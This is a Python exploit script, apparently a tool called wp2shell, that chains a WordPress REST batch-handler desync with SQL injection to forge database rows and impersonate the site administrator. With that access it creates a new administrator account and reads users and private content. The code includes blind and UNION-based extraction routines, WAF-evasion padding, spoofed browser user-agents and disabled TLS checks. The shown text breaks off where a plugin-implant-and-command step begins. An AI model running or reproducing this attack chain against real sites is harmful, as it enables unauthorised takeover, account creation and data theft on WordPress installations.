#!/usr/bin/env python3
"""
Pre-authentication remote code execution in WordPress core.

  * CVE-2026-63030 — the REST /batch/v1 handler loses sync between its handler
    table and its validation table once a sub-request path fails to parse, so a
    sub-request ends up dispatched through a handler it was never validated for.
  * CVE-2026-60137 — WP_Query pastes the `author__not_in` value directly into a
    SQL statement, so a string reaching it is injectable.

Nesting the batch twice lands an attacker string in author__not_in through the
public posts collection. A `UNION ALL SELECT` there does not read data -- it
*fabricates* result rows. Those fabricated posts carry `[embed]` markup, which
WordPress dutifully caches as real oembed_cache rows (an SQLi-to-write bridge).
A fabricated customizer changeset (authored as the real admin) plus a fabricated
`request` post that points at itself force WordPress to re-run its own request
pipeline as that administrator -- long enough for a queued account-creation call
to succeed. Finally: sign in, install a plugin, run a command.

Affected 6.8.0-6.8.5 / 6.9.0-6.9.4 / 7.0.0-7.0.1. Patched 6.8.6 / 6.9.5 / 7.0.2.
Use only against systems you are authorised to test.

    ./wp2shell_rce.py http://host:port
    ./wp2shell_rce.py http://host:port --exec "id; uname -a"
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import random
import re
import secrets
import http.client
import ssl
import statistics
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from html import unescape
from http.cookiejar import CookieJar

BROKEN_PATH = "http://:"            # wp_parse_url() rejects it -> triggers the handler desync
ACCOUNT_MAIL = "wp2shell.research"

# Pentest targets routinely use self-signed / mismatched TLS certs -> skip verification.
NO_TLS_VERIFY = ssl._create_unverified_context()


# Transient wire faults worth re-firing rather than aborting the whole target: a server
# node that answered a keep-less connection with an HTTP/2-framed reply (stdlib is HTTP/1.1
# only -> BadStatusLine "HTTP/2 ..."), a dropped connection, a truncated body, a flaky TLS
# handshake, or a connection reset.
_TRANSIENT = (
    http.client.BadStatusLine,       # e.g. server spoke HTTP/2 on an unexpected connection
    http.client.RemoteDisconnected,
    http.client.IncompleteRead,
    ConnectionError,                 # incl. ConnectionResetError / BrokenPipe
    ssl.SSLError,
)


def _send(opener, req, timeout, tries: int = 4):
    """Open `req`, retrying transient wire faults (see _TRANSIENT) before giving up.
    HTTPError is returned to the caller (a 500 is still a valid oracle signal); only
    connection/protocol-level faults are retried, with a short linear backoff."""
    last = None
    for attempt in range(tries):
        try:
            return opener.open(req, timeout=timeout)
        except urllib.error.HTTPError:
            raise                                     # real response -> let caller read it
        except urllib.error.URLError as e:
            last = e
            if not isinstance(e.reason, _TRANSIENT):
                raise
        except _TRANSIENT as e:
            last = e
        time.sleep(0.4 * (attempt + 1))
    raise last


# Realistic desktop browser User-Agents -- the stock "Python-urllib/3.x" is a dead giveaway
# in access logs / to a WAF. One is picked per run so a target sees a single consistent client.
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
)


def _random_ua() -> str:
    return random.choice(_USER_AGENTS)


def _make_opener(proxy: str | None = None, cookies: CookieJar | None = None,
                 user_agent: str | None = None):
    """Build a urllib opener: TLS-verification off, optional proxy, optional cookie jar.

    `proxy` routes both http and https through one URL (e.g. Burp: http://127.0.0.1:8080).
    When None, system/env proxies keep their default behaviour. `user_agent` overrides the
    default header on every request (falls back to a random realistic browser UA)."""
    handlers = [urllib.request.HTTPSHandler(context=NO_TLS_VERIFY)]
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    if cookies is not None:
        handlers.append(urllib.request.HTTPCookieProcessor(cookies))
    opener = urllib.request.build_opener(*handlers)
    # replace urllib's default ('User-agent', 'Python-urllib/x.y') addheader
    opener.addheaders = [("User-Agent", user_agent or _random_ua())]
    return opener


def _q(params: dict) -> str:
    return urllib.parse.urlencode(params)


def _flatten(prefix: str, val, out: list) -> None:
    """Flatten a nested dict/list into PHP array-notation form fields:
    requests[1][body][requests][0][method]=GET , etc."""
    if isinstance(val, dict):
        for k, v in val.items():
            _flatten(f"{prefix}[{k}]" if prefix else str(k), v, out)
    elif isinstance(val, list):
        for i, v in enumerate(val):
            _flatten(f"{prefix}[{i}]", v, out)
    else:
        out.append((prefix, "" if val is None else str(val)))


class WordPressTarget:
    """Speaks to one target: the confusion transport plus a blind boolean oracle."""

    def __init__(self, root: str, http_timeout: float = 30.0, proxy: str | None = None,
                 threads: int = 1, verbose: bool = False, user_agent: str | None = None):
        self.root = root.rstrip("/")
        self.endpoint = f"{self.root}/index.php?rest_route=/batch/v1"
        self.http_timeout = http_timeout
        self.proxy = proxy
        # one UA for the whole run (target opener + Operator share it -> looks like one browser)
        self.user_agent = user_agent or _random_ua()
        self.primer = BROKEN_PATH        # malformed sub-request path that desyncs the matcher
        self.threads = max(1, threads)   # concurrent extraction probes (I/O-bound)
        self.verbose = verbose
        self.impersonate = None          # force a specific uid instead of _first_admin()
        self.donor = "widgets"           # confusion donor route (widgets|categories|tags)
        self.per_page = -1               # forge per_page; -1 or a large positive both return all rows
        self.embed_base = None           # override oembed URL base (foreign vs self-embed test)
        self.form = False                # route via form body (no ?rest_route= URL) vs JSON
        self.permalink = None            # pretty-permalink prefix (e.g. "wp-json"): route via
                                         #   /wp-json/batch/v1 + JSON body -> no ?rest_route= in URL
                                         #   (bypass CF rules) AND payload stays out of $_POST
                                         #   (bypass Cerber's $_POST malware scanner)
        self.users_route = "/wp/v2/users"  # create-user path; case-vary/append ?query to evade a WAF
        self.prefix = None               # override table prefix (shared DB / custom prefix)
        self.dummy = 0                   # bytes of junk prepended as first param (WAF buffer overflow)
        self._dummy_str = None
        self._opener = _make_opener(proxy, user_agent=self.user_agent)
        self.mode = None            # "union", "bool" (X-WP-Total header), or "time" (SLEEP)
        self._delay = 0.35          # SLEEP() length; grown until the signal clears jitter
        self._cutoff = None
        self._margin = None

    def _dummy_value(self):
        """Cached url-safe junk string of self.dummy chars (or None if disabled)."""
        if self.dummy <= 0:
            return None
        if self._dummy_str is None:
            self._dummy_str = (secrets.token_urlsafe(self.dummy) * 2)[:self.dummy]
        return self._dummy_str

    # -- confusion transport ---------------------------------------------------
    def _fire(self, steps: list, wait: float | None = None) -> bytes:
        """Run `steps` behind two layers of batch confusion (they dispatch mis-handled)."""
        envelope = {
            "requests": [
                {"method": "POST", "path": self.primer},
                {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": steps}},
                {"method": "POST", "path": "/batch/v1", "body": {"requests": []}},
            ]
        }
        dummy = self._dummy_value()   # large junk to overflow a WAF's inspection buffer
        # In JSON/permalink modes the payload is in the *body*, so pad the body: a junk key
        # emitted BEFORE "requests" overflows a WAF's body inspection ahead of the SQLi, with
        # no URL-length limit (a ?dummy= query would 414 on nginx/Apache at ~8 KB and wouldn't
        # touch the body anyway). Form mode adds its own leading `dummy` field below.
        if dummy and not self.form:
            envelope = {"_": dummy, **envelope}
        if self.form:
            # rest_route + the whole batch as multipart/form-data, clean URL (no ?rest_route=)
            fields = ([("dummy", dummy)] if dummy else []) + [("rest_route", "/batch/v1")]
            _flatten("", envelope, fields)
            url = f"{self.root}/index.php"
            sep = "----wp2shell" + uuid.uuid4().hex
            parts = []
            for name, value in fields:
                parts.append(
                    f'--{sep}\r\nContent-Disposition: form-data; name="{name}"\r\n\r\n'
                    f'{value}\r\n')
            blob = ("".join(parts) + f"--{sep}--\r\n").encode()
            ctype = f"multipart/form-data; boundary={sep}"
        elif self.permalink:
            # pretty-permalink route: /wp-json/batch/v1 with the batch in the JSON body.
            # rest_route is the URL *path*, not a ?rest_route= query param (evades CF rules
            # keyed to that) and not a $_POST field (evades Cerber's $_POST malware scanner).
            url = f"{self.root}/{self.permalink.strip('/')}/batch/v1"
            blob = json.dumps(envelope).encode()
            ctype = "application/json"
        else:
            url = f"{self.root}/index.php?rest_route=/batch/v1"
            blob = json.dumps(envelope).encode()
            ctype = "application/json"
        req = urllib.request.Request(url, data=blob, method="POST",
                                     headers={"Content-Type": ctype})
        try:
            with _send(self._opener, req, wait or self.http_timeout) as r:
                return r.read()
        except urllib.error.HTTPError as e:
            # tolerate 500s: the injected sub-request already ran before a post-dispatch
            # fatal (e.g. Pantheon's WP_Error::header crash), so time-based extraction
            # still works even though the body/headers are lost.
            return e.read()

    def _inband_total(self, predicate: str):
        """In-band oracle: matched-row count from the confused sub-response's X-WP-Total
        header (bodies aren't reflected, but headers are). Returns int, or None if the
        header isn't readable (stripped by a WAF/proxy, collapsed batch body, etc.)."""
        payload = f"0) AND ({predicate}) -- x"
        try:
            raw = self._fire([
                {"method": "GET", "path": self.primer},
                {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": payload})},
                {"method": "GET", "path": "/wp/v2/posts"},
            ], wait=15)
            sub = json.loads(raw)["responses"][1]["body"]["responses"][1]
            return int(sub["headers"]["X-WP-Total"])
        except (ValueError, KeyError, IndexError, TypeError):
            return None

    def _timed(self, predicate: str) -> float:
        """One blind boolean probe; returns wall-clock time (SLEEP fires when predicate holds)."""
        payload = f"SELECT CASE WHEN ({predicate}) THEN SLEEP({self._delay}) ELSE 0 END"
        t0 = time.perf_counter()
        self._fire([
            {"method": "GET", "path": self.primer},
            {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": payload})},
            {"method": "GET", "path": "/wp/v2/posts"},
        ], wait=12)
        return time.perf_counter() - t0

    def arm(self, prefer: str = "auto"):
        """Select an extraction mode. Returns a human description (truthy) or None.

        prefer: "auto" tries in-band UNION (reads whole values from the reflected body) first,
        then the X-WP-Total boolean oracle, then time-based SLEEP. "union"/"bool"/"time"
        force one. Sets self.mode. When UNION works there is no need to probe the boolean oracles,
        so they are skipped.
        """
        if prefer in ("auto", "union"):
            if self.union("SELECT 1") == "1":     # body reflects -> UNION reads work
                self.mode = "union"
                return "in-band UNION read (body reflected)"
            if prefer == "union":
                return None
        if prefer in ("auto", "bool"):
            hi, lo = self._inband_total("1=1"), self._inband_total("1=2")
            if hi and lo == 0:                    # true>0, false=0 -> clean header oracle
                self.mode = "bool"
                return f"boolean X-WP-Total oracle (true={hi}, false=0)"
            if prefer == "bool":
                return None
        if prefer in ("auto", "time"):
            for _ in range(4):
                base = [self._timed("2=3") for _ in range(5)]
                hot = [self._timed("2=2") for _ in range(3)]
                b, h = statistics.median(base), statistics.median(hot)
                noise = statistics.median(abs(x - b) for x in base)
                if h - b > max(0.06, noise * 8):
                    self._cutoff, self._margin = (b + h) / 2, max(0.02, noise * 3)
                    self.mode = "time"
                    return f"time-based SLEEP oracle (baseline {b:.3f}s vs delayed {h:.3f}s)"
                self._delay *= 2
        return None

    def ask(self, predicate: str) -> bool:
        """Boolean oracle -- dispatches to the mode chosen by arm()."""
        if self.mode == "bool":
            total = self._inband_total(predicate)
            if total is None:                     # transient read miss -> one retry
                total = self._inband_total(predicate)
            return (total or 0) > 0
        dt = self._timed(predicate)
        if abs(dt - self._cutoff) > self._margin:
            return dt > self._cutoff
        votes = [dt, self._timed(predicate), self._timed(predicate)]
        return statistics.median(votes) > self._cutoff

    # -- blind extraction ------------------------------------------------------
    def _largest(self, template: str, lo: int, hi: int) -> int:
        """Largest v in [lo, hi] for which template.format(v) is true."""
        while lo < hi:
            probe = (lo + hi + 1) >> 1
            if self.ask(template.format(probe)):
                lo = probe
            else:
                hi = probe - 1
        return lo

    def _map(self, fn, items: list) -> list:
        """Run fn over items, concurrently when self.threads > 1 (order preserved)."""
        items = list(items)
        if self.threads > 1 and len(items) > 1:
            with ThreadPoolExecutor(max_workers=min(self.threads, len(items))) as ex:
                return list(ex.map(fn, items))
        return [fn(x) for x in items]

    def number(self, sql: str) -> int:
        if self.mode == "union":                  # union mode: read the value directly
            v = self.union(sql)
            return int(v) if (v is not None and v.lstrip("-").isdigit()) else 0
        scalar = f"COALESCE(({sql}),0)"
        span = 1
        while self.ask(f"{scalar}>={span}"):
            span <<= 1
        return self._largest(f"{scalar}>={{0}}", span >> 1, span)

    def numbers(self, sqls: list) -> list:
        """Extract several independent integers concurrently (one bisection each)."""
        return self._map(self.number, sqls)

    def text(self, sql: str, ceiling: int = 64) -> str:
        if self.mode == "union":                  # union mode: whole value in one request
            return self.union(sql) or ""
        scalar = f"COALESCE(({sql}),0x00)"
        length = self._largest(f"CHAR_LENGTH({scalar})>={{0}}", 0, ceiling)
        if length <= 0:
            return ""
        # each character position is an independent bisection -> extract them in parallel
        codes = self._map(
            lambda i: self._largest(f"ASCII(SUBSTRING({scalar},{i},1))>={{0}}", 32, 126),
            range(1, length + 1))
        return "".join(chr(c) for c in codes)

    # -- in-band UNION read (the fast extraction mode; arm() prefers it) --------
    def union(self, expr: str):
        """Forge one row whose post_title is |||HEX(expr)|||, run it through the widgets->posts
        confusion, and pull the value straight out of the reflected /wp/v2/posts body -- ONE
        round-trip for the whole value (any length), vs the blind oracle's per-character
        bisection. Returns the decoded string, or None if the marker wasn't reflected (body
        stripped by a proxy/WAF, or a 500 crash -> caller falls back to the boolean oracle).

        `AND 3=4` drops widgets' own rows so only the forged marker row survives; context=view
        + per_page=500 + orderby=none keep the widgets route happy (per_page must be a working
        positive -- -1/100 don't)."""
        marker = _Raw(f"CONCAT(0x7c7c7c,HEX(CAST(({expr}) AS CHAR)),0x7c7c7c)")
        row = fabricated_row(ID=999999, post_title=marker, post_status="publish", post_type="post")
        q = _q({"author_exclude": f"0) AND 3=4 UNION ALL SELECT {row} -- x",
                "context": "view", "per_page": 500, "orderby": "none"})
        raw = self._fire([
            {"method": "GET", "path": self.primer},
            {"method": "GET", "path": f"/wp/v2/widgets?{q}"},
            {"method": "GET", "path": "/wp/v2/posts"},
        ], wait=60)
        if self.verbose:
            _dump_batch(raw, "union-read")
        m = re.search(rb"\|\|\|([0-9A-Fa-f]*)\|\|\|", raw)
        if not m:
            return None
        try:
            return bytes.fromhex(m.group(1).decode()).decode("utf-8", "replace")
        except ValueError:
            return None

    def union_int(self, expr: str) -> int:
        v = self.union(expr)
        try:
            return int(v)
        except (TypeError, ValueError):
            return 0


def as_blob(text: str) -> str:
    """MySQL hex literal for a string (side-steps quoting inside the UNION)."""
    return f"0x{text.encode().hex()}" if text else "''"


class _Raw(str):
    """A fabricated_row value to emit verbatim as SQL (a raw expression, not a hex literal).
    Lets a forged column carry a subquery/function instead of a constant."""


# wp_posts columns, in table order. Anything not passed to fabricated_row defaults below.
_POST_COLUMNS = (
    "ID", "post_author", "post_date", "post_date_gmt", "post_content", "post_title",
    "post_excerpt", "post_status", "comment_status", "ping_status", "post_password",
    "post_name", "to_ping", "pinged", "post_modified", "post_modified_gmt",
    "post_content_filtered", "post_parent", "guid", "menu_order", "post_type",
    "post_mime_type", "comment_count",
)
_EPOCH = "2020-01-01 00:00:00"


def fabricated_row(**col) -> str:
    """Render one wp_posts row (as SQL literals) for UNION injection."""
    base = {
        "ID": 0, "post_author": 1,
        "post_date": _EPOCH, "post_date_gmt": _EPOCH,
        "post_content": "", "post_title": "", "post_excerpt": "",
        "post_status": "publish", "comment_status": "closed", "ping_status": "closed",
        "post_password": "", "post_name": "", "to_ping": "", "pinged": "",
        "post_modified": _EPOCH, "post_modified_gmt": _EPOCH,
        "post_content_filtered": "", "post_parent": 0, "guid": "",
        "menu_order": 0, "post_type": "post", "post_mime_type": "", "comment_count": 0,
    }
    base.update(col)
    cells = []
    for name in _POST_COLUMNS:
        v = base[name]
        if isinstance(v, _Raw):
            cells.append(str(v))               # raw SQL expression, emitted verbatim
        elif isinstance(v, int):
            cells.append(str(v))
        else:
            cells.append(as_blob(v))
    return ",".join(cells)


# oEmbed cache key = md5(url + serialize(size-attrs)); WP fixes width/height like so.
_SIZE_ATTRS = 'a:2:{s:5:"width";s:3:"111";s:6:"height";s:3:"111";}'


def cache_name(url: str) -> str:
    return hashlib.md5((url + _SIZE_ATTRS).encode()).hexdigest()


def _dump_batch(raw: bytes, label: str = "") -> None:
    """Print each (possibly nested) batch sub-response's status/code/message to stderr."""
    def walk(node, depth=0):
        if isinstance(node, dict):
            if {"status", "body"} <= node.keys():
                body = node.get("body")
                code = msg = ""
                if isinstance(body, dict):
                    code = body.get("code", "")
                    msg = str(body.get("message", ""))[:120]
                print(f"    {'  '*depth}[{node.get('status')}] {code} {msg}", file=sys.stderr)
                walk(body, depth + 1)
            else:
                for v in node.values():
                    walk(v, depth)
        elif isinstance(node, list):
            for v in node:
                walk(v, depth)
    print(f"[verbose] batch response ({label}):", file=sys.stderr)
    try:
        walk(json.loads(raw))
    except ValueError:
        print("    " + raw[:400].decode("utf-8", "replace"), file=sys.stderr)


class Exploit:
    def __init__(self, target: WordPressTarget):
        self.t = target
        self._prefix = None
        self._inband = None            # cached: does the target reflect forged rows (UNION usable)?

    def _reflects(self) -> bool:
        """True when in-band UNION mode is active. If arm() chose a boolean oracle we respect it;
        if the mode isn't established yet we probe once and, when the body reflects, SET union
        mode -- so number()/text() then read via UNION instead of blind bisection."""
        if self.t.mode == "union":
            return True
        if self.t.mode in ("bool", "time"):
            return False
        if self._inband is None:                  # mode not established yet -> probe
            self._inband = self.t.union("SELECT 1") == "1"
            if self._inband:
                self.t.mode = "union"
        return self._inband

    def read(self, sql: str, ceiling: int = 255):
        """Scalar read: UNION or the blind oracle per target.mode (established by arm/_reflects)."""
        self._reflects()
        return self.t.text(sql, ceiling)

    def read_int(self, sql: str) -> int:
        self._reflects()
        return self.t.number(sql)

    def union(self, expr: str):
        return self.t.union(expr)

    def union_int(self, expr: str) -> int:
        return self.t.union_int(expr)

    def _inject_rows(self, rows: list, tail: list | None = None, label: str = "inject"):
        """Push fabricated rows into the posts result set via the <donor>->posts confusion."""
        injected = "3=4 UNION ALL SELECT " + " UNION ALL SELECT ".join(rows) + " -- x"
        donor = self.t.donor
        # `context=view` is required (drives content rendering -> oembed). per_page/orderby only
        # keep widgets happy; on terms routes their schema rejects them and the injection comments
        # out WP's own ORDER BY/LIMIT anyway, so they are dropped there.
        params = {"author_exclude": f"0) AND {injected}", "context": "view"}
        if donor == "widgets":
            params.update({"per_page": self.t.per_page, "orderby": "none"})
        raw = self.t._fire([
            {"method": "GET", "path": self.t.primer},
            {"method": "GET", "path": f"/wp/v2/{donor}?" + _q(params)},
            {"method": "GET", "path": "/wp/v2/posts"},
            *(tail or []),
        ], wait=60)
        if self.t.verbose:
            _dump_batch(raw, label)
        return raw

    def _anchor_url(self) -> urllib.parse.SplitResult:
        # any self-URL works to seed the oembed cache; prefer a real post/page link,
        # fall back to the site root so no-public-post targets still work.
        for route in ("wp/v2/posts", "wp/v2/pages"):
            try:
                with self.t._opener.open(
                        f"{self.t.root}/index.php?rest_route=/{route}&per_page=1&_fields=link",
                        timeout=15) as r:
                    rows = json.loads(r.read())
                if isinstance(rows, list) and rows and rows[0].get("link"):
                    return urllib.parse.urlsplit(rows[0]["link"])
            except (urllib.error.URLError, ValueError):
                pass
        return urllib.parse.urlsplit(self.t.root + "/")   # homepage fallback

    def _prefix_of(self) -> str:
        if self.t.prefix:                 # explicit override (shared DBs / custom prefix)
            return self.t.prefix
        if self._prefix is None:
            # LIKE '%_posts'  ->  0x255f706f737473  (in-band UNION if reflected, else blind)
            posts = self.read(
                "SELECT TABLE_NAME FROM information_schema.TABLES "
                "WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME LIKE 0x255f706f737473 "
                "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1")
            if not re.fullmatch(r"[A-Za-z0-9_$]+", posts or ""):
                raise RuntimeError("failed to resolve the wp_posts table")
            self._prefix = posts[:-5]
        return self._prefix

    def _first_admin(self) -> int:
        p = self._prefix_of()
        marker = as_blob('s:13:"administrator";b:1;')
        # match any '...capabilities' key so multisite subsite keys (wp_<blogid>_capabilities)
        # and non-standard prefixes are covered, not just exact '<prefix>capabilities'.
        cap_like = "0x25" + "capabilities".encode().hex()   # LIKE '%capabilities'
        uid = self.read_int(
            f"SELECT u.ID FROM `{p}users` u JOIN `{p}usermeta` m ON m.user_id=u.ID "
            f"WHERE m.meta_key LIKE {cap_like} "
            f"AND LOCATE({marker},m.meta_value)>0 ORDER BY u.ID LIMIT 1")
        if uid < 1:
            raise RuntimeError(
                "no administrator found (custom role? multisite super-admin only? "
                "try --impersonate <uid> after finding one via SQLi)")
        return uid

    def _prime(self) -> tuple:
        """Seed three real oembed_cache rows and resolve prefix/admin. The elevation graph
        and every elevated tail (create-admin, in-band user read) build on these.
        Returns (tag, marks, cached_ids, admin_uid)."""
        tag = secrets.token_hex(6)
        anchor = urllib.parse.urlsplit(self.t.embed_base) if self.t.embed_base else self._anchor_url()
        marks = [urllib.parse.urlunsplit(
            (anchor.scheme, anchor.netloc, anchor.path, anchor.query, f"{tag}.{i}"))
            for i in range(3)]

        markup = "".join(f'[embed width="111" height="111"]{m}[/embed]' for m in marks)
        self._inject_rows([fabricated_row(post_content=markup, post_title="a", post_name="a")],
                          label="oembed-seed")

        prefix = self._prefix_of()
        posts_tbl = f"{prefix}posts"
        admin_uid = self.t.impersonate or self._first_admin()
        who = "forced" if self.t.impersonate else "first administrator"
        print(f"[*] resolved prefix={prefix!r}  |  impersonating {who} uid={admin_uid}")

        id_sqls = [
            f"SELECT ID FROM `{posts_tbl}` WHERE post_type={as_blob('oembed_cache')} "
            f"AND post_name={as_blob(cache_name(m))} ORDER BY ID DESC LIMIT 1"
            for m in marks]
        # in-band: read all 3 ids in ONE union request (CONCAT_WS); else blind (3 bisections)
        cached = None
        if self._reflects():
            blob = self.union("SELECT CONCAT_WS(0x2c," + ",".join(f"({s})" for s in id_sqls) + ")")
            if blob is not None:
                parts = blob.split(",")
                if len(parts) == 3 and all(p.lstrip("-").isdigit() for p in parts):
                    cached = [int(p) for p in parts]
        if cached is None:
            cached = self.t.numbers(id_sqls)      # blind fallback
        if any(pid < 1 for pid in cached):
            raise RuntimeError("oembed cache row was not created")
        if len(set(cached)) != 3:
            raise RuntimeError("oembed cache rows collided")
        print(f"[*] oembed cache rows created (write bridge OK): IDs {cached}")
        return tag, marks, cached, admin_uid

    def _graph(self, marks: list, cached: list, admin_uid: int) -> list:
        """The fabricated elevation graph: a customize_changeset authored as admin_uid that,
        rendered under the confusion, drives wp_set_current_user(admin) for the tail calls."""
        ring = 1_700_000_000 + random.randrange(90_000_000)
        menu, echo = ring + 1, ring + 2
        setting = json.dumps({
            f"nav_menu_item[{menu}]": {
                "value": {
                    "object_id": 0, "object": "", "menu_item_parent": 0, "position": 0,
                    "type": "custom", "title": "x", "url": f"https://{ACCOUNT_MAIL}",
                    "target": "", "attr_title": "", "description": "", "classes": "",
                    "xfn": "", "status": "publish", "nav_menu_term_id": 0, "_invalid": False,
                },
                "type": "nav_menu_item", "user_id": admin_uid,
            }
        }, separators=(",", ":"))
        return [
            fabricated_row(post_content=f'[embed width="111" height="111"]{marks[1]}[/embed]',
                           post_title="t", post_name="t"),
            fabricated_row(ID=cached[0], post_content=setting, post_status="future",
                           post_name=str(uuid.uuid4()), post_parent=ring,
                           post_type="customize_changeset"),
            fabricated_row(ID=ring, post_status="draft", post_name="r0", post_parent=cached[0]),
            fabricated_row(ID=cached[1], post_name="r1", post_parent=cached[0]),
            fabricated_row(ID=menu, post_name="m", post_parent=cached[2], post_type="nav_menu_item"),
            fabricated_row(ID=cached[2], post_status="parse", post_name="p",
                           post_parent=echo, post_type="request"),
            fabricated_row(ID=echo, post_status="draft", post_name="r2", post_parent=cached[2]),
        ]

    def hijack(self) -> tuple:
        """Full escalation: seed caches, fabricate the elevation graph, create an admin."""
        tag, marks, cached, admin_uid = self._prime()
        login = f"wp2shell_{tag}"
        secret = "Pwn!" + secrets.token_urlsafe(15)
        mail = f"{login}@{ACCOUNT_MAIL}"
        account = {"username": login, "email": mail, "password": secret,
                   "roles": ["administrator"]}
        route = self.t.users_route   # WP routes case-insensitively / strips ?query -> WAF evasion
        self._inject_rows(self._graph(marks, cached, admin_uid), tail=[
            {"method": "POST", "path": route, "body": account},
            {"method": "POST", "path": route, "body": account},
        ], label="escalate+create-admin")
        return login, secret, mail, cached   # cached = the 3 seeded oembed_cache post IDs

    def _read_collection(self, graph: list, base: str, is_item, key: str = "id",
                         extra: dict | None = None, per_page: int = 100,
                         max_pages: int = 20) -> list:
        """Paginated elevated in-band read of an allow_batch collection route (users, posts,
        pages, CPTs). The tail is sent TWICE: the desync drops the query string on one copy
        (-> default view context) but the other lands in the query-honoured slot and returns
        the full context=edit object. We keep the richest (most fields) copy per item key.
        Only collection routes work -- `/<id>/` single-item routes lose their path capture."""
        best = {}
        for page in range(1, max_pages + 1):
            params = {"context": "edit", "per_page": per_page, "page": page,
                      "orderby": "id", "order": "asc"}
            if extra:
                params.update(extra)
            step = {"method": "GET", "path": f"/wp/v2/{base}?{_q(params)}"}
            raw = self._inject_rows(graph, tail=[step, step], label=f"read {base} p{page}")
            fresh = 0
            for it in self._harvest(raw, is_item):
                k = it.get(key)
                prev = best.get(k)
                if prev is None:
                    fresh += 1
                    best[k] = it
                elif len(it) > len(prev):        # richer context=edit copy wins
                    best[k] = it
            if fresh == 0:                       # page surfaced nothing new -> done
                break
        return sorted(best.values(), key=lambda d: d.get(key) or 0)

    def list_users(self, per_page: int = 100, max_pages: int = 20) -> list:
        """Elevated in-band read of the full wp_users table (logins/emails/roles/registered),
        no admin created and no blind oracle. See _read_collection for the double-tap trick."""
        tag, marks, cached, admin_uid = self._prime()
        graph = self._graph(marks, cached, admin_uid)
        # a user object has id+slug+name and (unlike a post) no guid/type; avatar_urls is
        # NOT reliable -- it's absent when the site has avatars disabled.
        return self._read_collection(
            graph, "users",
            lambda d: "id" in d and "slug" in d and "name" in d and "guid" not in d,
            per_page=per_page, max_pages=max_pages)

    def read_content(self, per_page: int = 100, max_pages: int = 20) -> dict:
        """Elevated in-band read of every batchable post type at status=any + context=edit --
        surfaces private/draft/pending/trashed pages, posts and CPTs (form entries, orders,
        etc.) that no unauthenticated request can see. Returns {rest_base: [items]}."""
        tag, marks, cached, admin_uid = self._prime()
        graph = self._graph(marks, cached, admin_uid)
        out = {}
        for _slug, base in self._content_types():
            items = self._read_collection(
                graph, base, lambda d: "id" in d and "guid" in d,
                extra={"status": "any"}, per_page=per_page, max_pages=max_pages)
            if items:
                out[base] = items
        return out

    def _content_types(self) -> list:
        """Discover wp/v2 post-type collection rest_bases from the public REST index."""
        try:
            with self.t._opener.open(
                    f"{self.t.root}/index.php?rest_route=/wp/v2/types&context=view",
                    timeout=15) as r:
                types = json.loads(r.read())
        except (urllib.error.URLError, ValueError, OSError):
            types = {}
        bases = []
        for slug, info in (types.items() if isinstance(types, dict) else []):
            if not isinstance(info, dict):
                continue
            if (info.get("rest_namespace") or "wp/v2") != "wp/v2":
                continue
            base = info.get("rest_base") or slug
            if base in ("media",):            # attachment route isn't allow_batch
                continue
            bases.append((slug, base))
        return bases or [("post", "posts"), ("page", "pages")]

    @staticmethod
    def _harvest(raw: bytes, is_item) -> list:
        """Pull objects matching `is_item` out of the nested/desynced reflected batch body."""
        try:
            root = json.loads(raw.decode("utf-8", "replace"))
        except ValueError:
            return []
        found = []

        def walk(node):
            if isinstance(node, dict):
                if is_item(node):                 # matched item -> don't recurse into it
                    found.append(node)
                else:
                    for v in node.values():
                        walk(v)
            elif isinstance(node, list):
                for v in node:
                    walk(v)

        walk(root)
        return found


class Operator:
    """Authenticated actions once an admin exists: install a plugin, run a command."""

    def __init__(self, root: str, timeout: float = 30.0, proxy: str | None = None,
                 user_agent: str | None = None):
        self.root = root.rstrip("/")
        self.timeout = timeout
        self.ua = _make_opener(proxy, cookies=CookieJar(), user_agent=user_agent)

    def _open(self, path, data=None, headers=None):
        url = path if path.startswith("http") else self.root + path
        req = urllib.request.Request(url, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        return _send(self.ua, req, self.timeout).read().decode("utf-8", "replace")

    def login_reachable(self) -> bool:
        """Pre-flight (no creds): is /wp-login.php reachable AND showing a usable login form?
        Catches the cases where creating an admin would be wasted -- login blocked (403/WAF),
        removed/renamed (404), or redirected to an SSO/2FA wall (form absent). Does NOT catch a
        2FA that only triggers after a valid password (unavoidable pre-auth)."""
        try:
            html = self._open("/wp-login.php")
        except urllib.error.HTTPError:
            return False                       # 403 / 404 / etc.
        except urllib.error.URLError:
            return False
        # standard WP login form fields; if we were redirected to SSO/2FA these won't be present
        return 'name="log"' in html and 'name="pwd"' in html

    def sign_in(self, login: str, secret: str) -> bool:
        self._open("/wp-login.php")
        self._open("/wp-login.php", data=_q({
            "log": login, "pwd": secret, "wp-submit": "Log In",
            "redirect_to": f"{self.root}/wp-admin/", "testcookie": "1"}).encode())
        return login in self._open("/wp-admin/users.php")

    def implant_and_run(self, command: str, login: str | None = None,
                        oembed_ids: list | None = None) -> str:
        tag = secrets.token_hex(6)
        route = secrets.token_hex(10)
        stamp = secrets.token_hex(10)
